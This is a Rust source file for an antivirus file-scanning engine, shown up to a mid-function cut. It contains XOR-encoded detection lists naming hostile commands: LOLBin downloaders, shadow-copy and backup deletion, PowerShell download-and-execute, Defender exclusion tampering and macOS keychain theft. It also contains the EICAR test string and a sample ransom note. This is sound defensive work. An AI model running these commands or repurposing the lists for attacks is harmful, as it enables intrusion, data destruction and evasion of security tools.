//! 文件查杀引擎 / File scanning engine
//!
//! - 特征：EICAR 标准测试文件、勒索投放脚本（删卷影 / 关闭恢复 / 删本地快照）、
//!   PowerShell 编码下载执行、伪装成文档的可执行文件（双扩展名 / RLO 反转字符）
//! - 病毒库：SHA-256 精确特征与全量库哈希前缀（复用 [`crate::engine::scan::virusdb`]）
//! - 扫描方式：快速（下载 / 桌面 / 文档 / 临时 / 开机自启目录）、全盘（用户目录与应用目录）、
//!   自定义路径；可显示进度、可取消
//! - 实时：文件监控把新落地的可执行文件 / 脚本 / 小文件交给 [`on_access`]，命中即告警并隔离
//!
//! 只检查「候选文件」：可执行 / 脚本扩展名、可执行文件魔数、或体积很小（EICAR）的文件，
//! 普通文档与媒体文件不做全文读取，全盘扫描也能在数分钟内完成。

pub mod history;
pub mod intel_scan;
pub mod keyscan;
pub mod memscan;
pub mod removable;
pub mod sandbox;
pub mod schedule;
pub mod trust;
pub mod virusdb;

use std::collections::{HashSet, VecDeque};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant, SystemTime};

use sha2::{Digest, Sha256};

use crate::domain::{Severity, VirusDb};
use crate::engine::state::Shared;
use crate::platform;

/// 单文件最大检查体积
pub const MAX_FILE_BYTES: u64 = 64 * 1024 * 1024;
/// 体积不超过它的任何文件都做特征检查（EICAR 等测试 / 投放小文件）
const SMALL_FILE_BYTES: u64 = 4096;
/// 病毒库哈希比对的最小文件体积
const MIN_HASH_BYTES: usize = 16;
/// 特征串在源码中以 XOR 编码存放，编译期完成编码：程序文件里不出现明文特征，
/// 否则本程序自身（以及开发机上的构建产物）会被自己和其它杀软当成病毒
const OBF_KEY: [u8; 7] = [0x5A, 0xC3, 0x1F, 0x88, 0x26, 0xE1, 0x74];

pub(crate) const fn obf_encode<const N: usize>(s: &[u8; N]) -> [u8; N] {
    let mut out = [0u8; N];
    let mut i = 0;
    while i < N {
        out[i] = s[i] ^ OBF_KEY[i % OBF_KEY.len()];
        i += 1;
    }
    out
}

/// 编译期编码字节串字面量
macro_rules! obf {
    ($s:literal) => {{
        const E: &[u8] = &obf_encode($s);
        E
    }};
}

fn obf_decode(e: &[u8]) -> Vec<u8> {
    // 密钥经 black_box 读出：否则编译器会把「常量密文 ^ 常量密钥」在编译期算好，
    // 以立即数形式把明文特征写进程序（x86 上曾因此把本程序自身报成远控）
    let key = std::hint::black_box(OBF_KEY);
    let e = std::hint::black_box(e);
    e.iter().enumerate().map(|(i, b)| b ^ key[i % key.len()]).collect()
}

fn decode_all(enc: &[&[u8]]) -> Vec<String> {
    enc.iter().map(|e| String::from_utf8_lossy(&obf_decode(e)).into_owned()).collect()
}

// 以下子模块使用 obf! 宏，必须在宏定义之后声明
mod archive;
mod lure;
mod office;
mod persist;
mod ransom;
pub mod yara;

/// 宏自动执行入口
const MACRO_AUTO_ENC: &[&[u8]] = &[
    obf!(b"autoopen"),
    obf!(b"auto_open"),
    obf!(b"document_open"),
    obf!(b"documentopen"),
    obf!(b"workbook_open"),
    obf!(b"workbook_activate"),
    obf!(b"autoexec"),
    obf!(b"autoclose"),
    obf!(b"auto_close"),
    obf!(b"document_close"),
    obf!(b"workbook_beforeclose"),
];
pub(crate) fn macro_auto() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(MACRO_AUTO_ENC))
}
/// 宏执行系统命令
const MACRO_EXEC_ENC: &[&[u8]] = &[
    obf!(b"shell("),
    obf!(b"shell \""),
    obf!(b"wscript.shell"),
    obf!(b"shell.application"),
    obf!(b"powershell"),
    obf!(b"cmd /c"),
    obf!(b"cmd.exe"),
    obf!(b"mshta"),
    obf!(b"certutil"),
    obf!(b"regsvr32"),
    obf!(b"rundll32"),
    obf!(b"win32_process"),
    obf!(b"createprocess"),
    obf!(b"executeexcel4macro"),
    obf!(b"macscript"),
    obf!(b"do shell script"),
    obf!(b"virtualalloc"),
    obf!(b"rtlmovememory"),
    obf!(b"createthread"),
];
pub(crate) fn macro_exec() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(MACRO_EXEC_ENC))
}
/// 宏下载文件
const MACRO_FETCH_ENC: &[&[u8]] = &[
    obf!(b"urldownloadtofile"),
    obf!(b"msxml2.xmlhttp"),
    obf!(b"msxml2.serverxmlhttp"),
    obf!(b"microsoft.xmlhttp"),
    obf!(b"winhttp.winhttprequest"),
    obf!(b"adodb.stream"),
    obf!(b"internetexplorer.application"),
];
pub(crate) fn macro_fetch() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(MACRO_FETCH_ENC))
}
/// 系统自带程序下载 / 执行远程载荷（LOLBin）
const LOLBIN_ENC: &[&[u8]] = &[
    obf!(b"certutil -urlcache"),
    obf!(b"certutil.exe -urlcache"),
    obf!(b"certutil -f -urlcache"),
    obf!(b"bitsadmin /transfer"),
    obf!(b"bitsadmin.exe /transfer"),
    obf!(b"mshta http"),
    obf!(b"mshta.exe http"),
    obf!(b"mshta vbscript:"),
    obf!(b"mshta javascript:"),
    obf!(b"scrobj.dll"),
    obf!(b"rundll32 javascript:"),
    obf!(b"rundll32.exe javascript:"),
    obf!(b"msiexec /q /i http"),
    obf!(b"msiexec /i http"),
    obf!(b"msiexec.exe /i http"),
];
pub(crate) fn lolbin() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(LOLBIN_ENC))
}
/// macOS 窃密木马：伪造系统密码框并验证 / 读取钥匙串
const MAC_STEALER_ENC: &[&[u8]] = &[
    obf!(b"dscl . authonly"),
    obf!(b"dscl . -authonly"),
    obf!(b"security unlock-keychain"),
    obf!(b"find-generic-password"),
    obf!(b"chrome safe storage"),
];
pub(crate) fn mac_stealer() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(MAC_STEALER_ENC))
}
/// Office 远程模板注入 / Follina
const OFFICE_REMOTE_ENC: &[&[u8]] = &[obf!(b"attachedtemplate"), obf!(b"ms-msdt:"), obf!(b"search-ms:")];
pub(crate) fn office_remote() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(OFFICE_REMOTE_ENC))
}

/// EICAR 规范：文件以标准串开头，总长不超过 128 字节（其后只允许空白）
const EICAR_ENC: &[u8] = obf!(br"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*");

/// EICAR 标准测试串（运行时解码）
pub fn eicar() -> &'static [u8] {
    static E: OnceLock<Vec<u8>> = OnceLock::new();
    E.get_or_init(|| obf_decode(EICAR_ENC))
}

/// 演示用勒索信样本（STOP / Djvu 风格，无害文本），编码存放：引擎自身二进制里不出现明文勒索信
const SAMPLE_NOTE_ENC: &[u8] = obf!(b"ATTENTION!\r\nDon't worry, you can return all your files!\r\nAll your files like photos, databases, documents and other important are encrypted.\r\nDo not rename encrypted files. Payment in Bitcoin.\r\n");

/// 演示勒索信样本（运行时解码），用于截图演示与自检
pub fn sample_ransom_note() -> Vec<u8> {
    obf_decode(SAMPLE_NOTE_ENC)
}

const EXEC_EXTS: &[&str] = &[
    "exe", "dll", "scr", "com", "pif", "sys", "msi", "cpl", "ocx", "app", "dylib", "so", "bin", "elf",
];
const SCRIPT_EXTS: &[&str] = &[
    "bat", "cmd", "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "sh", "command", "zsh",
    "bash", "applescript", "scpt", "lnk", "reg",
];
const DOC_EXTS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif", "zip",
    "rar", "7z", "mp3", "mp4", "avi", "csv",
];
/// 不会被直接执行的数据 / 源码 / 配置扩展名（小文件规则跳过它们）
const DATA_EXTS: &[&str] = &[
    "json", "yaml", "yml", "toml", "xml", "plist", "md", "markdown", "rst", "csv", "tsv", "log", "lock", "map",
    "css", "scss", "less", "svg", "ts", "tsx", "jsx", "mjs", "cjs", "d", "h", "hpp", "c", "cc", "cpp", "rs", "go",
    "java", "kt", "swift", "m", "mm", "cs", "proto", "sql", "graphql", "gql", "vue", "svelte", "html", "htm",
    "ini", "cfg", "conf", "properties", "env", "gitignore", "gitattributes", "editorconfig", "license", "rlib",
    "rmeta", "o", "a", "idx", "pack", "timestamp", "fingerprint", "png", "jpg", "jpeg", "gif", "webp", "ico",
    "woff", "woff2", "ttf", "otf", "strings", "nib", "car", "icns", "db", "sqlite", "pyc",
];
/// 伪装用的可执行扩展名（双扩展名检测）
const DISGUISE_EXEC: &[&str] = &["exe", "scr", "com", "pif", "bat", "cmd", "js", "jse", "vbs", "vbe", "hta", "wsf", "app", "command"];

/// 检测引擎来源
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Engine {
    Signature,
    VirusDb,
    Heuristic,
}

impl Engine {
    pub fn label(self) -> &'static str {
        match self {
            Engine::Signature => "特征",
            Engine::VirusDb => "病毒库",
            Engine::Heuristic => "启发式",
        }
    }
}

/// 单个检出
#[derive(Clone, Debug)]
pub struct Detection {
    pub path: PathBuf,
    pub name: String,
    pub family: String,
    pub severity: Severity,
    pub engine: Engine,
    pub detail: String,
    pub sha256: String,
}

/// 扫描方式
#[derive(Clone, Debug, PartialEq)]
pub enum ScanMode {
    Quick,
    Full,
    Custom(Vec<PathBuf>),
}

impl ScanMode {
    pub fn label(&self) -> &'static str {
        match self {
            ScanMode::Quick => "快速查杀",
            ScanMode::Full => "全盘查杀",
            ScanMode::Custom(_) => "自定义查杀",
        }
    }
}

/// 扫描进度（界面线程读取，扫描线程写入）
#[derive(Default)]
pub struct Progress {
    pub scanned: AtomicU64,
    pub checked: AtomicU64,
    pub found: AtomicU64,
    pub cancel: AtomicBool,
    pub done: AtomicBool,
    pub current: Mutex<String>,
}

impl Progress {
    pub fn new() -> Arc<Self> {
        Arc::new(Self::default())
    }
}

/// 扫描结果
#[derive(Clone, Debug, Default)]
pub struct Report {
    pub detections: Vec<Detection>,
    /// 遍历的文件数
    pub scanned: u64,
    /// 做了特征 / 哈希检查的候选文件数
    pub checked: u64,
    /// 命中增量缓存（上次已确认干净且未改动）而免读的文件数
    pub cached: u64,
    pub elapsed: Duration,
    pub cancelled: bool,
}

// ---------------------------------------------------------------- 特征

fn lower_ext(path: &Path) -> String {
    path.extension()
        .and_then(|e| e.to_str())
        .map(|e| e.to_ascii_lowercase())
        .unwrap_or_default()
}

fn is_eicar(data: &[u8]) -> bool {
    let e = eicar();
    data.len() <= 128
        && data.starts_with(e)
        && data[e.len()..].iter().all(|b| b.is_ascii_whitespace() || *b == 0x1a)
}

fn has_exec_magic(head: &[u8]) -> bool {
    head.starts_with(b"MZ")
        || head.starts_with(b"\x7fELF")
        || head.starts_with(&[0xCF, 0xFA, 0xED, 0xFE])
        || head.starts_with(&[0xCE, 0xFA, 0xED, 0xFE])
        || head.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE])
        || head.starts_with(b"#!")
}

/// 小写、压缩连续空白，便于匹配脚本命令
fn normalize(text: &[u8]) -> String {
    let s = String::from_utf8_lossy(text).to_ascii_lowercase();
    let mut out = String::with_capacity(s.len());
    let mut space = false;
    for c in s.chars() {
        // cmd 的 ^ 与 PowerShell 的 ` 是词内转义符，常用来混淆命令（v^s^s^admin、i`ex）
        if c == '^' || c == '`' {
            continue;
        }
        if c.is_whitespace() {
            if !space {
                out.push(' ');
            }
            space = true;
        } else {
            out.push(c);
            space = false;
        }
    }
    out
}

/// 勒索投放脚本中摧毁恢复能力的命令
const RECOVERY_KILL_ENC: &[&[u8]] = &[
    obf!(b"vssadmin delete shadows"),
    obf!(b"vssadmin.exe delete shadows"),
    obf!(b"vssadmin resize shadowstorage"),
    obf!(b"shadowcopy delete"),
    obf!(b"win32_shadowcopy | remove-wmiobject"),
    obf!(b"wbadmin delete catalog"),
    obf!(b"wbadmin delete systemstatebackup"),
    obf!(b"recoveryenabled no"),
    obf!(b"bootstatuspolicy ignoreallfailures"),
    obf!(b"tmutil deletelocalsnapshots"),
    obf!(b"tmutil disable"),
];
fn recovery_kill() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(RECOVERY_KILL_ENC))
}
const PS_EXEC_ENC: &[&[u8]] = &[
    obf!(b"iex("),
    obf!(b"iex ("),
    obf!(b"invoke-expression"),
    obf!(b"-encodedcommand"),
    obf!(b" -enc "),
    obf!(b" -e jab"),
    obf!(b"[scriptblock]::create"),
];
fn ps_exec() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(PS_EXEC_ENC))
}
/// 把远程 / 编码内容取进内存（随后交给 iex 执行）；DownloadFile、BITS 是落盘下载，单独不构成内存执行
const PS_FETCH_ENC: &[&[u8]] = &[
    obf!(b"downloadstring("),
    obf!(b"downloaddata("),
    obf!(b"invoke-webrequest"),
    obf!(b"invoke-restmethod"),
    obf!(b"frombase64string("),
];
fn ps_fetch() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(PS_FETCH_ENC))
}

/// 关闭 / 绕过系统杀软（窃密木马安装器常见：先把自己加入 Defender 排除项）
const AV_TAMPER_ENC: &[&[u8]] = &[
    obf!(b"add-mppreference -exclusionpath"),
    obf!(b"add-mppreference -exclusionprocess"),
    obf!(b"add-mppreference -exclusionextension"),
    obf!(b"set-mppreference -disablerealtimemonitoring $true"),
    obf!(b"set-mppreference -disablerealtimemonitoring 1"),
    obf!(b"set-mppreference -disableioavprotection $true"),
    obf!(b"windows defender\\exclusions\\paths"),
    obf!(b"disableantispyware /t reg_dword /d 1"),
    obf!(b"spctl --master-disable"),
];
fn av_tamper() -> &'static [String] {
    static V: OnceLock<Vec<String>> = OnceLock::new();
    V.get_or_init(|| decode_all(AV_TAMPER_ENC))
}

fn script_signature(path: &Path, data: &[u8]) -> Option<(String, String, Severity, String)> {
    let head = &data[..data.len().min(2 * 1024 * 1024)];
    let ext = lower_ext(path);
    // 快捷方式与 UTF-16 脚本的参数是宽字符：去掉 0 字节后再匹配
    let wide = ext == "lnk" || head.starts_with(&[0xFF, 0xFE]) || head.iter().take(512).filter(|b| **b == 0).count() > 64;
    let raw: std::borrow::Cow<[u8]> = if wide {
        std::borrow::Cow::Owned(head.iter().copied().filter(|b| *b != 0).collect())
    } else {
        std::borrow::Cow::Borrowed(head)
    };
    let text = normalize(&strip_comments(&ext, &raw));
    let kills: Vec<&str> = recovery_kill().iter().map(String::as_str).filter(|p| text.contains(p)).collect();
    if !kills.is_empty() {
        return Some((
            "Ransom.Dropper.RecoveryKill".into(),
            "勒索投放脚本".into(),
            Severity::Critical,
            format!("脚本包含摧毁系统恢复能力的命令：{}", kills.join("、")),
        ));
    }
    if let Some(sig) = ransom::pre_encrypt_cleanup(&text) {
        return Some(sig);
    }
    let tamper: Vec<&str> = av_tamper().iter().map(String::as_str).filter(|p| text.contains(p)).collect();
    if !tamper.is_empty() && !in_dependency_tree(path) {
        return Some((
            "Trojan.DefenseEvasion.AvTamper".into(),
            "关闭 / 绕过系统杀软".into(),
            Severity::High,
            format!("脚本把路径加入杀软排除项或关闭实时防护：{}", tamper.join("、")),
        ));
    }
    if let Some(k) = lolbin().iter().find(|k| text.contains(k.as_str())) {
        return Some((
            "Trojan.Downloader.LOLBin".into(),
            "系统程序下载木马".into(),
            Severity::High,
            format!("借系统自带程序下载或执行远程代码（{}）", k.trim()),
        ));
    }
    if ext == "lnk"
        && text.contains("powershell")
        && (text.contains("-w hidden") || text.contains("-windowstyle hidden") || text.contains("-w 1 ") || text.contains("-nop"))
    {
        return Some((
            "Trojan.LNK.PowerShell".into(),
            "恶意快捷方式".into(),
            Severity::High,
            "快捷方式会隐藏窗口运行 PowerShell，常伪装成文档图标诱导双击".into(),
        ));
    }
    if text.contains("display dialog") && text.contains("hidden answer") {
        if let Some(k) = mac_stealer().iter().find(|k| text.contains(k.as_str())) {
            return Some((
                "Trojan.Stealer.macOS.FakePrompt".into(),
                "macOS 窃密木马".into(),
                Severity::High,
                format!("脚本伪造系统密码框骗取登录密码，并验证密码 / 读取钥匙串（{}）", k.trim()),
            ));
        }
    }
    // 单行批处理启动改名的 LuaJIT 解释器执行混淆文本（GitHub 投毒压缩包的固定结构）
    if matches!(ext.as_str(), "bat" | "cmd") && text.len() < 512 && text.contains("luajit") && text.contains(".txt") {
        return Some((
            "Trojan.Loader.LuaJIT".into(),
            "LuaJIT 加载器".into(),
            Severity::High,
            "批处理用 LuaJIT 解释器执行文本文件中的混淆脚本（常见于投毒仓库压缩包）".into(),
        ));
    }
    // 父进程经标准输入管道送入 Base64 脚本、在内存中解码执行
    if text.contains("[console]::in.readtoend()") && text.contains("frombase64string(") {
        return Some((
            "Trojan.Loader.StdinPowerShell".into(),
            "内存执行 PowerShell".into(),
            Severity::High,
            "脚本从标准输入读取 Base64 内容并在内存中解码执行".into(),
        ));
    }
    if matches!(ext.as_str(), "ps1" | "psm1" | "bat" | "cmd" | "vbs" | "js" | "hta" | "wsf" | "lnk") {
        // 取内容与执行必须挨在一起（真实投放脚本一两行内完成）：大型打包脚本里相隔很远的同名字符串不算
        if let Some((f, e)) = near_pair(&text, ps_fetch(), ps_exec(), 600).filter(|_| !official_installer(&text)) {
            return Some((
                "Trojan.Downloader.PowerShell".into(),
                "下载执行木马".into(),
                Severity::High,
                format!("脚本下载 / 解码后直接执行代码（{} + {}）", f.trim(), e.trim()),
            ));
        }
    }
    None
}

/// 在 `text` 中找相距不超过 `window` 字节的一对 (a, b) 特征
fn near_pair<'a>(text: &str, a: &'a [String], b: &'a [String], window: usize) -> Option<(&'a String, &'a String)> {
    let pos = |set: &'a [String]| -> Vec<(usize, &'a String)> {
        set.iter().flat_map(|k| text.match_indices(k.as_str()).take(64).map(move |(i, _)| (i, k))).collect()
    };
    let (pa, pb) = (pos(a), pos(b));
    for (i, ka) in &pa {
        if let Some((_, kb)) = pb.iter().find(|(j, _)| i.abs_diff(*j) <= window) {
            return Some((ka, kb));
        }
    }
    None
}

/// 去掉脚本注释行（PowerShell `#`、批处理 `rem` / `::`、VBS `'`）：注释里的示例命令不会执行
fn strip_comments<'a>(ext: &str, data: &'a [u8]) -> std::borrow::Cow<'a, [u8]> {
    let is_comment: fn(&str) -> bool = match ext {
        "ps1" | "psm1" => |l| l.starts_with('#') && !l.starts_with("#requires"),
        "bat" | "cmd" => |l| l.starts_with("::") || l.starts_with("rem ") || l == "rem" || l.starts_with("@rem "),
        "vbs" | "vbe" => |l| l.starts_with('\'') || l.starts_with("rem "),
        _ => return std::borrow::Cow::Borrowed(data),
    };
    let text = String::from_utf8_lossy(data);
    let kept: Vec<&str> = text.lines().filter(|l| !is_comment(&l.trim_start().to_ascii_lowercase())).collect();
    std::borrow::Cow::Owned(kept.join("\n").into_bytes())
}

/// 官方包管理器的一行安装命令（下载安装脚本并执行属于其标准用法）
fn official_installer(text: &str) -> bool {
    ["community.chocolatey.org/install.ps1", "chocolatey.org/install.ps1", "get.scoop.sh", "dot.net/v1/dotnet-install.ps1"]
        .iter()
        .any(|u| text.contains(u))
}

/// 依赖缓存 / 第三方包目录：开源项目的 CI 脚本常在这里关闭杀软，属于正常开发内容
fn in_dependency_tree(path: &Path) -> bool {
    let p = path.to_string_lossy().replace('\\', "/").to_ascii_lowercase();
    ["/go/pkg/mod/", "/node_modules/", "/site-packages/", "/.m2/repository/", "/.gradle/caches/", "/.cargo/registry/"]
        .iter()
        .any(|d| p.contains(d))
}

/// 伪装成文档的可执行文件：`发票.pdf.exe`、含 RLO 反转字符的文件名
fn disguise_signature(path: &Path) -> Option<(String, String, Severity, String)> {
    let name = path.file_name()?.to_string_lossy().to_string();
    if name.contains('\u{202E}') {
        return Some((
            "Heur.Disguise.RLO".into(),
            "伪装文件名".into(),
            Severity::High,
            "文件名包含 RLO 反转字符，显示的扩展名与真实类型不一致".into(),
        ));
    }
    let lower = name.to_ascii_lowercase();
    let parts: Vec<&str> = lower.rsplitn(3, '.').collect();
    let script_exec = !matches!(parts.first().copied(), Some("exe" | "scr" | "com" | "pif" | "app"));
    let archive = matches!(parts.get(1).copied(), Some("zip" | "rar" | "7z"));
    // `Iterator.zip.js`、`lodash.zip.js` 之类是 JS 模块的方法名：脚本类只认真正的文档扩展名，
    // 且第三方包目录中的源码不算伪装
    let package_tree = {
        let p = path.to_string_lossy();
        p.contains("node_modules") || p.contains("site-packages") || p.contains("/.git/")
    };
    if parts.len() == 3
        && DISGUISE_EXEC.contains(&parts[0])
        && DOC_EXTS.contains(&parts[1])
        && !(script_exec && (archive || package_tree))
    {
        return Some((
            "Heur.Disguise.DoubleExt".into(),
            "伪装成文档的可执行文件".into(),
            Severity::High,
            format!("双扩展名 .{}.{}：看起来是文档，打开即执行程序", parts[1], parts[0]),
        ));
    }
    None
}

/// 可执行文件中的唯一特征串（来自公开威胁分析报告引用的样本字符串；编码存放）
const BINARY_SIGS_ENC: &[(&str, &str, &[u8])] = &[
    (
        "Backdoor.RogueAuthority",
        "白加黑侧加载远控",
        obf!(b"NoManOrWomanIsWorthYourTearsAndTheOneWhoIsWontMakeYouCry"),
    ),
    ("Backdoor.RogueAuthority", "白加黑侧加载远控", obf!(b"\xC7\xAC\x19\xAB\xD4\x06\x31\x6D")),
    ("Backdoor.RogueAuthority", "白加黑侧加载远控", obf!(b"Global\\CreateWorld_")),
    ("Trojan.Stealer.LuaLoader", "窃密木马", obf!(b"a1u4xbodohy2cqdc2n0i336qy9tcap8w64yb424")),
];

/// 解码后的二进制特征：(名称, 家族, 特征串)
pub(crate) fn binary_sigs() -> &'static [(&'static str, &'static str, Vec<u8>)] {
    static V: OnceLock<Vec<(&'static str, &'static str, Vec<u8>)>> = OnceLock::new();
    V.get_or_init(|| BINARY_SIGS_ENC.iter().map(|(n, f, e)| (*n, *f, obf_decode(e))).collect())
}

fn binary_signature(data: &[u8]) -> Option<(String, String, Severity, String)> {
    if !has_exec_magic(data) {
        return None;
    }
    for (name, family, needle) in binary_sigs() {
        if memchr::memmem::find(data, needle).is_some() {
            return Some((
                (*name).into(),
                (*family).into(),
                Severity::Critical,
                format!("可执行文件包含已知恶意家族的唯一特征（{} 字节特征串）", needle.len()),
            ));
        }
    }
    None
}

/// 图片结束标记之后还拼接了可执行文件（借浏览器缓存 / 图片投递载荷）
fn appended_executable(path: &Path, data: &[u8]) -> Option<(String, String, Severity, String)> {
    let end = match lower_ext(path).as_str() {
        "png" if data.starts_with(b"\x89PNG") => memchr::memmem::find(data, b"IEND").map(|i| i + 8),
        "jpg" | "jpeg" if data.starts_with(&[0xFF, 0xD8]) => memchr::memmem::rfind(data, &[0xFF, 0xD9]).map(|i| i + 2),
        "gif" if data.starts_with(b"GIF8") => memchr::memmem::rfind(data, &[0x00, 0x3B]).map(|i| i + 2),
        _ => None,
    }?;
    let tail = data.get(end..)?;
    let mz = memchr::memmem::find(tail, b"MZ")?;
    let pe = &tail[mz..];
    // e_lfanew 指向 PE\0\0 才算有效 PE，避免压缩数据偶然出现 MZ
    let lfanew = u32::from_le_bytes(pe.get(0x3C..0x40)?.try_into().ok()?) as usize;
    if lfanew < 0x40 || lfanew > 4096 || pe.get(lfanew..lfanew + 4)? != b"PE\0\0" {
        return None;
    }
    Some((
        "Trojan.Dropper.AppendedPE".into(),
        "图片夹带可执行文件".into(),
        Severity::High,
        format!("图片结束标记之后拼接了 {} 字节的 Windows 可执行文件", tail.len() - mz),
    ))
}

/// 图片尾部夹带检查的体积上限（只读较小的图片，避免全盘扫描读取整个相册）
const IMAGE_CHECK_BYTES: u64 = 8 * 1024 * 1024;

/// 是否值得检查（扩展名 / 魔数 / 小文件）
pub fn is_candidate(path: &Path, len: u64) -> bool {
    if len == 0 || len > MAX_FILE_BYTES {
        return false;
    }
    let ext = lower_ext(path);
    if EXEC_EXTS.contains(&ext.as_str()) || SCRIPT_EXTS.contains(&ext.as_str()) || ext.is_empty() {
        return true;
    }
    if ransom::note_candidate(path, &ext, len) {
        return true;
    }
    if persist::is_startup_script(path) && len <= 1024 * 1024 {
        return true;
    }
    // 启动项 plist 决定开机运行什么：虽是数据文件也要读
    if crate::engine::sensors::watch::persistence::is_persistence_path(path) && len <= 256 * 1024 {
        return true;
    }
    // 钓鱼载体：PDF / OneNote / 镜像都读；网页只读够装下走私载荷的大文件（开发机上小 html 极多）
    if lure::LURE_EXTS.contains(&ext.as_str()) {
        let web = matches!(ext.as_str(), "html" | "htm" | "shtml" | "xhtml" | "svg");
        return !web || len >= lure::SMUGGLE_MIN_B64 as u64;
    }
    if len <= SMALL_FILE_BYTES {
        // 纯数据 / 源码 / 配置文件不会被系统直接执行，也不是 EICAR 的载体：不读，
        // 开发机上这类小文件动辄几十万个，是全盘扫描最大的耗时来源
        return !DATA_EXTS.contains(&ext.as_str());
    }
    if matches!(ext.as_str(), "png" | "jpg" | "jpeg" | "gif") && len <= IMAGE_CHECK_BYTES {
        return true;
    }
    // 压缩包与 Office 文档：解开检查内部文件与宏
    // docx / xlsx / pptx 不能带宏，数量又多：不单独读（在压缩包内时仍会检查）
    let macro_free = matches!(ext.as_str(), "docx" | "dotx" | "xlsx" | "pptx");
    if (archive::ARCHIVE_EXTS.contains(&ext.as_str()) || office::MACRO_EXTS.contains(&ext.as_str()))
        && !macro_free
        && len <= archive::ARCHIVE_MAX_BYTES
    {
        return true;
    }
    disguise_signature(path).is_some()
}

fn sha256_hex(data: &[u8]) -> String {
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let digest = Sha256::digest(data);
    let mut out = String::with_capacity(64);
    for b in digest {
        out.push(HEX[(b >> 4) as usize] as char);
        out.push(HEX[(b & 0xF) as usize] as char);
    }
    out
}

/// 检查单个文件；`trusted` 为用户信任的 SHA-256
pub fn scan_file(path: &Path, db: &VirusDb, trusted: &HashSet<String>) -> Option<Detection> {
    let meta = std::fs::symlink_metadata(path).ok()?;
    if !meta.is_file() || !is_candidate(path, meta.len()) {
        return None;
    }
    scan_known(path, meta.len(), db, trusted)
}

/// 已知是候选文件（遍历时已拿到长度）时直接检查，省一次 stat
fn scan_known(path: &Path, len: u64, db: &VirusDb, trusted: &HashSet<String>) -> Option<Detection> {
    let ext = lower_ext(path);
    let file = std::fs::File::open(path).ok()?;
    let mut data = Vec::with_capacity(len.min(MAX_FILE_BYTES) as usize);
    file.take(MAX_FILE_BYTES).read_to_end(&mut data).ok()?;
    // 无扩展名的大文件只有带可执行魔数才继续
    if ext.is_empty() && data.len() as u64 > SMALL_FILE_BYTES && !has_exec_magic(&data) && !persist::is_startup_script(path) {
        return None;
    }
    let sha = sha256_hex(&data);
    if trusted.contains(&sha) {
        return None;
    }
    let (sig, engine) = analyze(path, &ext, &data, &sha, db, 0)?;
    let (name, family, severity, mut detail) = sig;
    // 只在检出时读下载来源（一次扩展属性读取），便于溯源封堵
    if let Some(origin) = platform::origin::download_origin(path) {
        detail.push_str(&format!(" · 来源：{origin}"));
    }
    Some(Detection { path: path.to_path_buf(), name, family, severity, engine, detail, sha256: sha })
}

/// 一次检出：(名称, 家族, 等级, 说明) + 引擎
pub(crate) type Hit = ((String, String, Severity, String), Engine);

/// 对文件内容做全部检查；`path` 用于扩展名与文件名规则，压缩包内条目用虚拟路径，`depth` 为压缩包嵌套层数
fn analyze(path: &Path, ext: &str, data: &[u8], sha: &str, db: &VirusDb, depth: u8) -> Option<Hit> {
    let ext = ext.to_string();
    if is_eicar(&data) {
        return Some((
            (
                "EICAR-Test-File".into(),
                "测试文件".into(),
                Severity::High,
                "EICAR 标准反病毒测试文件（无害，用于验证查杀是否生效）".into(),
            ),
            Engine::Signature,
        ));
    }
    // 几字节的文件不可能是恶意程序：情报源里偶有空文件 / 单字符文件的哈希，命中即误报
    if let Some(entry) = (data.len() >= MIN_HASH_BYTES).then(|| db.check_hash(&sha)).flatten() {
        let family = if entry.family.is_empty() { "未知家族".to_string() } else { entry.family.clone() };
        let severity = match entry.severity.as_str() {
            "Critical" => Severity::Critical,
            "Medium" => Severity::Medium,
            "Low" | "Info" => Severity::Info,
            _ => Severity::High,
        };
        return Some((
            (
                format!("Malware.{}", family.replace(' ', "")),
                family,
                severity,
                format!(
                    "文件 SHA-256 命中病毒库{}",
                    if entry.tags.is_empty() { String::new() } else { format!("（{}）", entry.tags.join(", ")) }
                ),
            ),
            Engine::VirusDb,
        ));
    }
    // LOLDrivers 漏洞 / 恶意驱动：恶意驱动在哪都报，漏洞驱动只在用户可写目录报（正规软件会装在 Program Files）
    if has_exec_magic(data) {
        if let Some(f) = crate::engine::detect::byovd::Finding::check(&path.display().to_string(), sha) {
            if f.malicious || crate::engine::detect::byovd::user_writable(&f.path) {
                return Some((f.scan_hit(), Engine::Signature));
            }
        }
    }
    if let Some(sig) = binary_signature(&data) {
        return Some((sig, Engine::Signature));
    }
    // 病毒库里没有哈希的新勒索变种：可执行文件内嵌勒索信
    if let Some(sig) = ransom::embedded_note(data) {
        return Some((sig, Engine::Heuristic));
    }
    // 内置与用户自定义 YARA 规则
    if let Some(sig) = yara::scan(data) {
        return Some((sig, Engine::Signature));
    }
    if let Some(sig) = appended_executable(path, &data) {
        return Some((sig, Engine::Heuristic));
    }
    if let Some(sig) = office::macro_signature(path, &ext, data) {
        return Some((sig, Engine::Heuristic));
    }
    if let Some(sig) = lure::lure_signature(&ext, data) {
        return Some((sig, Engine::Heuristic));
    }
